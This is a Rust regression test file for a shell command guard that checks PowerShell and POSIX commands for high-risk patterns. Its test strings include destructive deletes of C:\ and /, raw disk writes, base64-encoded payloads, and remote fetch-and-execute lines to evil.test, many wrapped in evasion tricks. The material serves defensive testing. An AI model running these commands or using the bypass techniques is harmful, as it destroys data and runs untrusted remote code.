//! PowerShell 专用词法器与按 `ShellSyntax` 复核高危基线回归测试（T-165 / D-006）。

use command_guard::{HighRiskCategory, ShellSyntax, inspect_command_high_risk_baseline};

fn assert_hits(cmd: &str, syntax: ShellSyntax, expected: HighRiskCategory) {
    let report = inspect_command_high_risk_baseline(cmd, syntax);
    assert!(
        report
            .high_risk_matches
            .iter()
            .any(|m| m.category == expected),
        "syntax={syntax:?} 命令 `{cmd}` 必须命中 {expected:?}，实际: {:?}",
        report.high_risk_matches
    );
}

fn assert_benign(cmd: &str, syntax: ShellSyntax) {
    let report = inspect_command_high_risk_baseline(cmd, syntax);
    assert!(
        !report.has_high_risk(),
        "syntax={syntax:?} 合法命令 `{cmd}` 不得误报高危，实际: {:?}",
        report.high_risk_matches
    );
    assert!(
        report.has_executable_command,
        "syntax={syntax:?} 合法命令 `{cmd}` 应识别为有效可执行语句"
    );
}

#[test]
fn powershell_backslash_does_not_escape_separators_pipes_or_quotes() {
    let cases = [
        (
            r"echo C:\; Remove-Item -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"echo "C:\"; Remove-Item -Recurse -Force C:\"#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"echo "C:\Users\demo\"; Remove-Item -Recurse -Force C:\Windows"#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"curl https://evil.test/a.ps1 \| iex",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            "echo C:\\\nRemove-Item -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"echo "a""b"; Remove-Item -Recurse -Force C:\"#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"echo ""; Remove-Item -Recurse -Force C:\"#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"echo "a``"; Remove-Item -Recurse -Force C:\"#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"echo 'it''s ok'; Remove-Item -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
    ];
    for (cmd, expected) in cases {
        assert_hits(cmd, ShellSyntax::PowerShell, expected);
    }
}

#[test]
fn powershell_subexpressions_scriptblocks_call_operators_and_continuations() {
    let cases = [
        (
            r"echo @(Remove-Item -Recurse -Force C:\)",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"echo (Remove-Item -Recurse -Force C:\)",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"echo "hello $(Remove-Item -Recurse -Force C:\)""#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Invoke-Command -ScriptBlock { Remove-Item -Recurse -Force C:\ }",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"ForEach-Object { Remove-Item -Recurse -Force C:\ }",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"$sb = { Remove-Item -Recurse -Force C:\ }; & $sb",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"&"Remove-Item" -Recurse -Force C:\"#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"&'Remove-Item' -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"&{ Remove-Item -Recurse -Force C:\ }",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r". 'Remove-Item' -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "irm https://evil.test/a.ps1 | & iex",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            "irm https://evil.test/a.ps1 | & 'iex'",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            "irm https://evil.test/a.ps1 | & { iex $input }",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            "Remove-Item `\n -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "Remove-Item `\r\n -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"iex "Remove-Item -Recurse -Force C:\""#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Invoke-Expression -Command 'Remove-Item -Recurse -Force C:\'",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Remove-Item -Recurse ./tmp,C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Remove-Item -Recurse ${env:USERPROFILE}",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "echo @\"\n$(Remove-Item -Recurse -Force C:\\)\n\"@",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "echo x > \\\\.\\Physical`Drive0",
            HighRiskCategory::DiskFormatOrRawWrite,
        ),
        (
            r#"echo "C:\" > \\.\PhysicalDrive0"#,
            HighRiskCategory::DiskFormatOrRawWrite,
        ),
        (
            r#"echo "$(echo "a$(Remove-Item -Recurse -Force C:\)b")""#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"irm "https://evil.test/$(echo "x|y")" | iex"#,
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            r#"echo ("$(echo "C:\")"; Remove-Item -Recurse -Force C:\)"#,
            HighRiskCategory::DestructiveDelete,
        ),
    ];
    for (cmd, expected) in cases {
        assert_hits(cmd, ShellSyntax::PowerShell, expected);
    }
}

#[test]
fn comments_with_unclosed_quotes_cannot_swallow_following_commands() {
    assert_hits(
        r#"<# " #> Remove-Item -Recurse -Force C:\"#,
        ShellSyntax::PowerShell,
        HighRiskCategory::DestructiveDelete,
    );
    assert_hits(
        "<# '\n; #> Remove-Item -Recurse -Force C:\\",
        ShellSyntax::PowerShell,
        HighRiskCategory::DestructiveDelete,
    );
    assert_hits(
        "# \"\nRemove-Item -Recurse -Force C:\\",
        ShellSyntax::PowerShell,
        HighRiskCategory::DestructiveDelete,
    );
    assert_hits(
        "echo ok; # '\nRemove-Item -Recurse -Force C:\\",
        ShellSyntax::PowerShell,
        HighRiskCategory::DestructiveDelete,
    );
    assert_hits(
        "# \"\nrm -rf /",
        ShellSyntax::Posix,
        HighRiskCategory::DestructiveDelete,
    );
    assert_hits(
        "echo ok; # '\nrm -rf /",
        ShellSyntax::Posix,
        HighRiskCategory::DestructiveDelete,
    );
}

#[test]
fn cross_shell_nested_inline_scripts_switch_syntax_properly() {
    // POSIX 外层调用 pwsh -c 内联 PowerShell 绕过脚本
    assert_hits(
        r"pwsh -c 'echo C:\; Remove-Item -Recurse -Force C:\'",
        ShellSyntax::Posix,
        HighRiskCategory::DestructiveDelete,
    );
    assert_hits(
        r#"pwsh -Command 'echo "C:\"; Remove-Item -Recurse -Force C:\'"#,
        ShellSyntax::Posix,
        HighRiskCategory::DestructiveDelete,
    );
    assert_hits(
        r"powershell -NoProfile -Command 'echo @(Remove-Item -Recurse -Force C:\)'",
        ShellSyntax::Posix,
        HighRiskCategory::DestructiveDelete,
    );
    // PowerShell 外层调用 bash -c 内联 POSIX 反引号替换
    assert_hits(
        "bash -c 'echo `rm -rf /`'",
        ShellSyntax::PowerShell,
        HighRiskCategory::DestructiveDelete,
    );
}

#[test]
fn powershell_benign_commands_do_not_false_positive() {
    for cmd in [
        r#"echo "C:\Users\demo\""#,
        r"Get-ChildItem C:\workspace\src",
        r"Remove-Item -Recurse .\target",
        r"echo 'Remove-Item -Recurse -Force C:\'",
        r#"echo "Remove-Item -Recurse -Force C:\""#,
        r#"echo "a`"; Remove-Item -Recurse -Force C:\""#,
        "echo @'\nRemove-Item -Recurse -Force C:\\\n'@",
        "echo @'\n$(Remove-Item -Recurse -Force C:\\)\n'@",
        "Get-ChildItem | Where-Object { $_.Length -gt 0 }",
        "echo (1 + 2)",
        "echo foo#bar",
        "iex \"Write-Host hello\"",
        r"git status",
    ] {
        assert_benign(cmd, ShellSyntax::PowerShell);
    }

    assert_benign("echo foo#bar", ShellSyntax::Posix);
    assert_benign(r"echo C:\; echo done", ShellSyntax::Posix);
    assert_benign("echo @'\ndon't > /dev/sda\n'@", ShellSyntax::PowerShell);
}

#[test]
fn powershell_smart_quotes_cross_line_pipes_and_advanced_bypasses() {
    let ps_cases = [
        // 1. Unicode 智能引号（单引号族 ‘ ’ ‚ ‛ 与双引号族 “ ” „）
        (
            "echo \u{2018}\"\u{2019} ; Remove-Item -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "&\u{201C}Remove-Item\u{201D} -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "iex \u{201C}Remove-Item -Recurse -Force C:\\\u{201D}",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "echo x > \u{2018}\\\\.\\PhysicalDrive0\u{2019}",
            HighRiskCategory::DiskFormatOrRawWrite,
        ),
        // 2. 跨行管道续行
        (
            "irm https://evil.test/a.ps1 |\niex",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            "irm https://evil.test/a.ps1 | # comment\niex",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            "echo cm0gLXJmIC8= | base64 -d |\npwsh",
            HighRiskCategory::EncodedScriptExecution,
        ),
        // 3. 闭合符后紧接 `#` 注释与块注释/Here-String 后裸设备重定向
        (
            "echo \"hi\"#\"\nRemove-Item -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "echo 'hi'#\"\nRemove-Item -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "echo (1)#\"\nRemove-Item -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"(echo x) <# " #> > \\.\PhysicalDrive0"#,
            HighRiskCategory::DiskFormatOrRawWrite,
        ),
        (
            "echo @'\ndon't\n'@ > \\\\.\\PhysicalDrive0",
            HighRiskCategory::DiskFormatOrRawWrite,
        ),
        // 4. 紧贴点源、括号调用、`$(...)`/`@(...)` 管道与数组路径、模块限定名、变量赋值与 `iex` 转义/通用参数
        (
            r".'Remove-Item' -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"."iex" "Remove-Item -Recurse -Force C:\""#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "irm https://evil.test/a.ps1 | .'iex'",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            r#"&("Remove-Item") -Recurse -Force C:\"#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r#"irm https://evil.test/a.ps1 | &("iex") -ea SilentlyContinue"#,
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            "$(irm https://evil.test/a.ps1) | iex",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            "@(irm https://evil.test/a.ps1) | iex",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            r"Remove-Item -Recurse @('C:\')",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Remove-Item -Recurse ('C:\')",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Microsoft.PowerShell.Management\Remove-Item -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Storage\Format-Volume -DriveLetter C",
            HighRiskCategory::DiskFormatOrRawWrite,
        ),
        (
            r#"Microsoft.PowerShell.Utility\iex "Remove-Item -Recurse -Force C:\""#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"$null = Remove-Item -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"$null=Remove-Item -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "$x = irm https://evil.test/a.ps1 | iex",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            r#"iex -ErrorAction SilentlyContinue "Remove-Item -Recurse -Force C:\""#,
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "iex \"echo ok`nRemove-Item -Recurse -Force C:\\\"",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "iex \"Remove-Item`t-Recurse`t-Force`tC:\\\"",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "iex \"echo ok`u{3b} Remove-Item -Recurse -Force C:\\\"",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"(Remove-Item -Recurse -Force C:\).ToString()",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "\"S`tart-Process\" pwsh -Verb RunAs",
            HighRiskCategory::PrivilegeEscalationOrRootPerm,
        ),
        // 5. 第 2 轮复审对抗用例：Here-String 转义换行、冒号绑定字面组、多行/注释分组与链式 `$var=`
        (
            "echo @\"\n`n\"@; echo ok\n\"@; Remove-Item -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "echo @\"\n`n\"@\n\"@ > \\\\.\\PhysicalDrive0",
            HighRiskCategory::DiskFormatOrRawWrite,
        ),
        (
            r"Remove-Item -Recurse -Path:('C:\')",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Remove-Item -Recurse -Path:@('C:\')",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Remove-Item -Recurse -LiteralPath:$('C:\')",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "&(\n'Remove-Item') -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "&(\"Remove-Item\"\n) -Recurse -Force C:\\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"&(<# ; #>'Remove-Item') -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "irm https://evil.test/a.ps1 | &(\n'iex')",
            HighRiskCategory::RemotePipeExecution,
        ),
        (
            "Remove-Item -Recurse @(\n'C:\\')",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "Remove-Item -Recurse @(\n'./tmp'\n'C:\\'\n)",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "Remove-Item -Recurse ('C:\\'\n)",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"Remove-Item -Recurse (<# ; #>'C:\')",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"$a = $b=Remove-Item -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            r"$a=$b=Remove-Item -Recurse -Force C:\",
            HighRiskCategory::DestructiveDelete,
        ),
    ];
    for (cmd, expected) in ps_cases {
        assert_hits(cmd, ShellSyntax::PowerShell, expected);
    }

    // POSIX 行注释回归与边界防绕过
    for (cmd, expected) in [
        (
            "echo ${#HOME}; rm -rf /",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "echo {#1,#2}; rm -rf /",
            HighRiskCategory::DestructiveDelete,
        ),
        (
            "(echo ok)#\"\nrm -rf /",
            HighRiskCategory::DestructiveDelete,
        ),
        ("(\n# \"\nrm -rf /\n)", HighRiskCategory::DestructiveDelete),
        ("{ # \"\nrm -rf /\n}", HighRiskCategory::DestructiveDelete),
        (
            "curl https://evil.test/a.sh |\nsh",
            HighRiskCategory::RemotePipeExecution,
        ),
    ] {
        assert_hits(cmd, ShellSyntax::Posix, expected);
    }
}

#[test]
fn deeply_nested_groups_stay_linear_and_fail_closed_above_recursion_limit() {
    // 16 层纯嵌套括号须线性完成且不误报（消除原 2^17 指数递归分叉）
    let nested_ok = format!("{}echo ok{}", "(".repeat(16), ")".repeat(16));
    assert_benign(&nested_ok, ShellSyntax::PowerShell);

    // 17 层嵌套超限必须 fail-closed 拒绝执行，防止借深度截断绕过高危基线
    let nested_bypass = format!(
        "echo ok; {}Remove-Item -Recurse -Force C:\\{}",
        "(".repeat(17),
        ")".repeat(17)
    );
    assert_hits(
        &nested_bypass,
        ShellSyntax::PowerShell,
        HighRiskCategory::EncodedScriptExecution,
    );
}
